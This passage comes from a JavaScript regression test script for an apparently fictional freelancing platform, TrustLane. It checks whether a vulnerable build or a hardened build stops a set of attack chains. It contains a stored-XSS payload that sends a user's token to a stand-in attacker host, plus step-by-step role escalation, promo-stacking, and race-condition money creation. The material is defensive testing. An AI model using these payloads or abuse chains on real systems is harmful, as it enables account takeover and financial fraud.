  check('LEDGER', `every wallet reconciles with its ledger (${label})`, exp(bad.length === 0, bad.length > 0), `${bad.length} mismatched`);
}

T.chainA = async (tok) => {
  log('=== CHAIN A: Freelancer -> Platform Admin (V06 -> V01 -> V04) ===');
  const u = await registerAndLogin('chainA', 'freelancer');
  const s1 = await patch('/me', { token: u.token, body: { role: 'admin' } });
  log(`  step 1 PATCH /me {role:admin} -> ${show(s1)}`);
  const t2 = await login(u.email);
  const claims = jwt.decode(t2);
  log(`  step 2 re-login, new token claims: ${short(claims)}`);
  const w = await post('/wallet/withdrawals', { token: tok.CLIENT2, body: { amountCents: 500 } });
  const s3 = await post(`/admin/withdrawals/${w.json?.id}/approve`, { token: t2 });
  log(`  step 3 approve withdrawal ${w.json?.id} with that token -> ${show(s3)}`);
  const s3b = await get('/admin/users', { token: t2 });
  log(`  step 3b GET /admin/users with that token -> HTTP ${s3b.status}`);
  check('CHAIN-A', exp('chain broken at step 1 (role not assignable); steps 2-3 also fail', 'chain completes: freelancer approves a withdrawal as admin'),
    exp(s1.status === 400 && s3.status === 403 && s3b.status === 403, s1.status === 200 && s3.status === 200), `step1 ${s1.status}, step3 ${s3.status}, admin list ${s3b.status}`);
};

T.chainB = async (tok) => {
  log('=== CHAIN B: stored XSS -> stolen Arbitrator token -> unassigned evidence + rigged resolution (V08 -> V01 -> V05) ===');
  const payload = `<img src=x onerror="fetch('https://attacker.invalid/?t='+localStorage.token)">please review`;
  const s1 = await post('/contracts/1/messages', { token: tok.FREE1, body: { body: payload } });
  log(`  step 1 Freelancer1 plants payload in contract 1 chat -> stored body: ${short(s1.json?.body)}`);
  const s1ok = /onerror/.test(s1.json?.body || '');
  log(`  step 1 response CSP: ${s1.headers.get('content-security-policy') || 'none'}`);
  const s2 = await get('/contracts/1/messages', { token: tok.ARB2 });
  const delivered = (s2.json || []).some?.((m) => /onerror/.test(m.body || ''));
  log(`  step 2 victim Arbitrator2 (not assigned) opens contract 1 chat -> HTTP ${s2.status}; payload delivered: ${!!delivered}`);
  log('  step 3 attacker now replays Arbitrator2\'s exfiltrated bearer token (simulated by using it directly):');
  const s3 = await get('/disputes/1/evidence', { token: tok.ARB2 });
  log(`         GET /disputes/1/evidence (unassigned) -> ${show(s3, 160)}`);
  const s4 = await post('/disputes/1/resolve', { token: tok.ARB2, body: { resolution: 'Resolved in favour of the freelancer', outcome: 'release' } });
  log(`         POST /disputes/1/resolve (unassigned) -> ${show(s4)}`);
  const vulnOk = s1ok && delivered && s3.status === 200 && s4.status === 200;
  const hardOk = !s1ok && s2.status === 403 && s3.status === 403 && s4.status === 403;
  check('CHAIN-B', exp('chain broken at step 1 (markup stripped, CSP) and at steps 2-4 (403)', 'chain completes: payload stored and delivered, evidence read, dispute resolved'), exp(hardOk, vulnOk),
    `stored-markup=${s1ok}, delivered=${!!delivered}, evidence ${s3.status}, resolve ${s4.status}`);
};

T.chainC = async () => {
  log('=== CHAIN C: promo stacking -> fund own milestone -> race release -> dispute+refund -> withdraw (V13 -> V12) ===');
  const c = await registerAndLogin('mallory-client', 'client');
  const f = await registerAndLogin('mallory-free', 'freelancer');
  log(`  attacker controls client ${c.email} (id ${c.id}) and freelancer ${f.email} (id ${f.id}); both start at 0`);
  const promo = [];
  for (let i = 0; i < 3; i++) promo.push((await post('/wallet/promo/redeem', { token: c.token, body: { code: 'WELCOME10' } })).status);
  const funded = await balance(c.token);
  log(`  step 1 redeem WELCOME10 x3 -> ${promo.join(',')}; attacker client balance ${funded}`);
  const amount = 3000;
  const job = await post('/jobs', { token: c.token, body: { title: 'self-dealing job', description: 'x', category: 'web', budgetCents: amount } });
  const prop = await post(`/jobs/${job.json.id}/proposals`, { token: f.token, body: { coverLetter: 'ok', priceCents: amount } });
  const con = await post(`/proposals/${prop.json.id}/accept`, { token: c.token });
  const ms = await post(`/contracts/${con.json.id}/milestones`, { token: c.token, body: { title: 'self-dealing milestone', amountCents: amount } });
  const fund = await post(`/milestones/${ms.json.id}/fund`, { token: c.token });
  log(`  step 2 fund own ${amount}-cent milestone with promo money -> ${show(fund)}`);
  let msId = ms.json.id; let step2Broken = fund.status !== 200;
  if (step2Broken) {
    // keep testing the later links with a milestone the single legitimate promo credit can pay for
    const ms2 = await post(`/contracts/${con.json.id}/milestones`, { token: c.token, body: { title: 'within-means milestone', amountCents: 1000 } });
    const f2 = await post(`/milestones/${ms2.json.id}/fund`, { token: c.token });
    log(`         (chain broken here; continuing with a 1000-cent milestone to test the remaining links: fund -> HTTP ${f2.status})`);
    msId = ms2.json.id;
  }
  await post(`/milestones/${msId}/submit`, { token: f.token });
  await post(`/milestones/${msId}/approve`, { token: c.token });
  const rs = await concurrentRelease(c.token, msId, 8);
  const fb = await balance(f.token);
  log(`  step 3 8 concurrent releases -> ${rs.map((r) => r.status).join(',')}; attacker freelancer balance ${fb}`);
  const d = await post(`/disputes/milestones/${msId}/dispute`, { token: c.token, body: { reason: 'claw back' } });
  const rf = await post(`/milestones/${msId}/refund`, { token: c.token });
  const cb = await balance(c.token);
  log(`  step 4 dispute the RELEASED milestone -> HTTP ${d.status}; refund -> HTTP ${rf.status}; attacker client balance ${cb}`);
  const wd = fb > 0 ? await post('/wallet/withdrawals', { token: f.token, body: { amountCents: fb } }) : { status: 0 };
  log(`  step 5 freelancer withdraws ${fb} -> HTTP ${wd.status}`);
  const total = fb + cb;
  log(`  attacker put in 0 of their own money and now holds/withdrew ${total} cents (legitimate maximum: one promo credit = 1000)`);
  const releases = rs.filter((r) => r.status === 200).length;
  const hardOk = promo.join() === '200,409,409' && step2Broken && releases === 1 && d.status === 409 && rf.status === 409 && total <= 1000;
  const vulnOk = total > 1000;
  check('CHAIN-C', exp('chain broken at step 1 (promo 409) -> step 2 (402), and steps 3-4 also blocked; no money created', 'chain completes: money created from nothing'),
    exp(hardOk, vulnOk), `promo ${promo.join('/')}, releases ${releases}/8, dispute ${d.status}, refund ${rf.status}, attacker total ${total}`);
};

T.legit = async (tok) => {
  log('=== LEGITIMATE FLOWS: register -> login -> agency -> job -> proposal -> contract -> milestone -> fund -> submit -> approve -> release -> upload -> message -> dispute -> withdrawal ===');
  const cl = await registerAndLogin('legit-client', 'client');
  const fr = await registerAndLogin('legit-free', 'freelancer');
  check('LEGIT', 'register + login (client and freelancer)', !!cl.token && !!fr.token && !!cl.id && !!fr.id, `ids ${cl.id}/${fr.id}`);
  const rt = await post('/auth/login', { body: { email: cl.email, password: PW }, csrf: false });
  const rr = await post('/auth/refresh', { body: { refreshToken: rt.json?.refreshToken } });
  check('LEGIT', 'refresh token exchange', rr.status === 200 && !!rr.json?.accessToken, `HTTP ${rr.status}`);
  const ag = await post('/agencies', { token: tok.ADMIN, body: { name: `Legit Agency ${RUN}` } });
  check('LEGIT', 'create agency', ag.status === 201, `HTTP ${ag.status}`);
  tok.ADMIN = await login('admin@trustlane.test'); // creating an agency changes the creator's agency -> hardened bumps token_version
  const mem = await get(`/agencies/${ag.json?.id}/members`, { token: tok.ADMIN });
  check('LEGIT', 'list own agency members', mem.status === 200, `HTTP ${mem.status}`);
  // fund the new client from an existing client (legit transfer)
  await post('/wallet/transfer', { token: tok.CLIENT1, body: { toUserId: cl.id, amountCents: 20000 } });
  const job = await post('/jobs', { token: cl.token, body: { title: 'Legit job', description: 'Build a thing', category: 'web', budgetCents: 15000 } });
  const prop = await post(`/jobs/${job.json?.id}/proposals`, { token: fr.token, body: { coverLetter: 'I can do it', priceCents: 15000 } });
  const con = await post(`/proposals/${prop.json?.id}/accept`, { token: cl.token });
  check('LEGIT', 'post job, propose, accept -> contract', job.status === 201 && prop.status === 201 && con.status === 201, `${job.status}/${prop.status}/${con.status}`);
  const ms = await post(`/contracts/${con.json?.id}/milestones`, { token: cl.token, body: { title: 'M1', amountCents: 10000 } });
  const s = {};
  s.fund = (await post(`/milestones/${ms.json?.id}/fund`, { token: cl.token })).status;
  s.upload = (await upload(fr.token, ms.json?.id, 'deliverable.png', PNG, 'image/png')).status;
  s.submit = (await post(`/milestones/${ms.json?.id}/submit`, { token: fr.token })).status;
  s.approve = (await post(`/milestones/${ms.json?.id}/approve`, { token: cl.token })).status;
  const rel = await post(`/milestones/${ms.json?.id}/release`, { token: cl.token, headers: { 'Idempotency-Key': `legit-${RUN}` } });
  s.release = rel.status;
  log(`  milestone ${ms.json?.id}: ${Object.entries(s).map(([k, v]) => `${k} ${v}`).join(', ')}; release body ${short(rel.json)}`);
  check('LEGIT', 'milestone fund -> upload -> submit -> approve -> release', s.fund === 200 && s.upload === 201 && s.submit === 200 && s.approve === 200 && s.release === 200, JSON.stringify(s));
  const dup = await post(`/milestones/${ms.json?.id}/release`, { token: cl.token, headers: { 'Idempotency-Key': `legit-${RUN}` } });
  check('V12', 'idempotent replay of the release', dup.status === 409, `HTTP ${dup.status}`);
  const msg = await post(`/contracts/${con.json?.id}/messages`, { token: fr.token, body: { body: 'Delivered, thanks!' } });
  check('LEGIT', 'party sends a message', msg.status === 201, `HTTP ${msg.status}`);
  const ms2 = await post(`/contracts/${con.json?.id}/milestones`, { token: cl.token, body: { title: 'M2', amountCents: 3000 } });
  await post(`/milestones/${ms2.json?.id}/fund`, { token: cl.token });
  await post(`/milestones/${ms2.json?.id}/submit`, { token: fr.token });
  const dsp = await post(`/disputes/milestones/${ms2.json?.id}/dispute`, { token: cl.token, body: { reason: 'Deliverable incomplete' } });
  check('LEGIT', 'party opens a dispute on SUBMITTED work', dsp.status === 201, `HTTP ${dsp.status}`);
  const fb = await balance(fr.token);
  const wd = await post('/wallet/withdrawals', { token: fr.token, body: { amountCents: fb } });
  check('LEGIT', `freelancer withdraws earnings (${fb})`, wd.status === 201 && (await balance(fr.token)) === 0, `HTTP ${wd.status}`);
};

T.v14 = async () => {
  log('=== V14: rate limiting (run against a server with the PRODUCTION default limits) ===');
  const codes = [];
  for (let i = 0; i < 12; i++) codes.push((await post('/auth/login', { body: { email: 'client1@trustlane.test', password: 'wrong' }, csrf: false })).status);
  log(`  12 wrong-password logins: ${codes.join(' ')}`);
  check('V14', 'login throttled after 8 attempts', exp(codes.slice(0, 8).every((c) => c === 401) && codes.slice(8).every((c) => c === 429), codes.every((c) => c === 401)), codes.join(','));
  const rc = [];
  for (let i = 0; i < 12; i++) rc.push((await post('/auth/reset', { body: { email: 'client2@trustlane.test', token: 'guess' + i, newPassword: 'Whatever123!' } })).status);
  log(`  12 reset-token guesses: ${rc.join(' ')}`);
  check('V14', 'password reset (/auth/reset) throttled after 10 attempts', exp(rc.slice(0, 10).every((c) => c === 400) && rc.slice(10).every((c) => c === 429), rc.every((c) => c === 400)), rc.join(','));
  const fc = [];
  for (let i = 0; i < 6; i++) fc.push((await post('/auth/forgot', { body: { email: 'nobody@trustlane.test' } })).status);
  log(`  6 forgot-password requests: ${fc.join(' ')}`);
  check('V14', 'forgot-password throttled after 5 requests', exp(fc.slice(0, 5).every((c) => c === 200) && fc[5] === 429, fc.every((c) => c === 200)), fc.join(','));
};

// ---------------------------------------------------------------- main
(async () => {
  log(`TrustLane regression run - build: ${BUILD} - api: ${BASE} - ${new Date().toISOString()}`);
  log(`Node ${process.version}. Fresh database, schema + seed, synthetic accounts only.`);
  log('Legend: each check is named after the ATTACK (or the legitimate flow) it exercises. PASS means the build behaved');
  log(`as expected for a ${BUILD} build: ${HARD ? 'the attack is BLOCKED and legitimate flows WORK' : 'the attack still REPRODUCES (backend/ is unchanged)'}. FAIL means it did not.`);
  log('');
  if ((await health()) !== 200) { console.error('API not reachable'); process.exit(2); }
  if (ONLY === 'v14') {
    await T.v14();
  } else {
    await snapshotBalances();
    const tok = {};
    for (const [k, e] of Object.entries({ CLIENT1: 'client1', CLIENT2: 'client2', FREE1: 'free1', FREE2: 'free2', MGR1: 'mgr1', MGR2: 'mgr2', ARB1: 'arb1', ARB2: 'arb2', ADMIN: 'admin' })) {
      tok[k] = await login(`${e}@trustlane.test`);
      if (!tok[k]) { console.error('login failed for ' + e); process.exit(2); }
    }
    const ctx = {};
    const order = HARD
      ? ['avail', 'v01', 'v02', 'v03', 'v04', 'v05', 'v06', 'v07', 'v08', 'v09v10', 'v11', 'chainB', 'v12', 'disputes', 'v13', 'withdraw', 'chainA', 'chainC', 'legit']
      : ['v01', 'v02', 'v03', 'v04', 'v05', 'v06', 'v07', 'v08', 'v09v10', 'v11', 'chainB', 'v12', 'disputes', 'v13', 'withdraw', 'chainA', 'chainC', 'legit']; // vulnerable: crash test last
    // chainB runs before the dispute tests: those legitimately assign an arbitrator to contract 1.
    for (const name of order) {
      try { await T[name](tok, ctx); } catch (e) { check(name.toUpperCase(), 'test raised an exception', false, e.stack); }
      log('');
    }
    log('=== LEDGER RECONCILIATION (balance change since seed vs SUM of ledger rows) ===');
    await reconcile('end of run');
    log('');
    if (!HARD) { await T.avail(tok); log(''); }
    const h = await health();
    log(`/health at end of run -> HTTP ${h}`);
    if (HARD) check('AVAIL', 'process still up at end of the whole run', h === 200, `HTTP ${h}`);
  }
  const pass = results.filter((r) => r.ok).length;
  log('');
  log(`SUMMARY (${BUILD}): ${pass}/${results.length} checks matched the expected ${HARD ? 'hardened (blocked / working)' : 'vulnerable (attack reproduces)'} outcome`);
  for (const r of results.filter((x) => !x.ok)) log(`  MISMATCH ${r.id}: ${r.what} -> ${r.detail}`);
  if (OUT) fs.writeFileSync(OUT, lines.join('\n') + '\n');
  if (args.json) fs.writeFileSync(args.json, JSON.stringify(results, null, 2));
  if (pool) await pool.end();
  process.exit(pass === results.length ? 0 : 1);
})();
